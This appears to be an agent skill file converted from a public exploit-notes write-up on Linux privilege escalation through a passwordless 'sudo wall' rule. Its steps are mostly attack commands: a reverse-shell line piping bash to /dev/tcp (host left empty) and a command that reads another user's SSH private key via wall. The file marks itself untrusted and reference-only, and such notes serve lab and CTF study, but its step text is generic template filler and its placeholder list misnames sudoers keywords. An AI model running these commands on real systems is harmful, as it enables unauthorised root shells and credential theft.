---
id: challenge-sudo-wall-privilege-escalation-935573
name: sudo wall privilege escalation
description: Public write-up for sudo wall privilege escalation.
category: pwn
triggers: [sudo wall privilege escalation, general, unknown, sudo, wall, privilege, escalation]
tools: []
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-e35ecd0b3e22
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# sudo wall privilege escalation

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-e35ecd0b3e22.json` (`TECH-D05F4BF5DA1122AB`)
**Source validation:** `imported`

## When to use

- sudo wall privilege escalation
- general
- Unknown

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
sudo -l

(ALL) NOPASSWD: wall
```

### 2. Documented command 2

Run the documented command 2 and inspect its output.

```bash
# Reverse shell
sudo wall "$(bash -c 'bash -i >& /dev/tcp// 0>&1')"

# Gets a SSH private key of another user
sudo wall "$(cat /home/user/.ssh/id_rsa)"
```

## Placeholders to review

`ALL`, `NOPASSWD`, `SSH`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
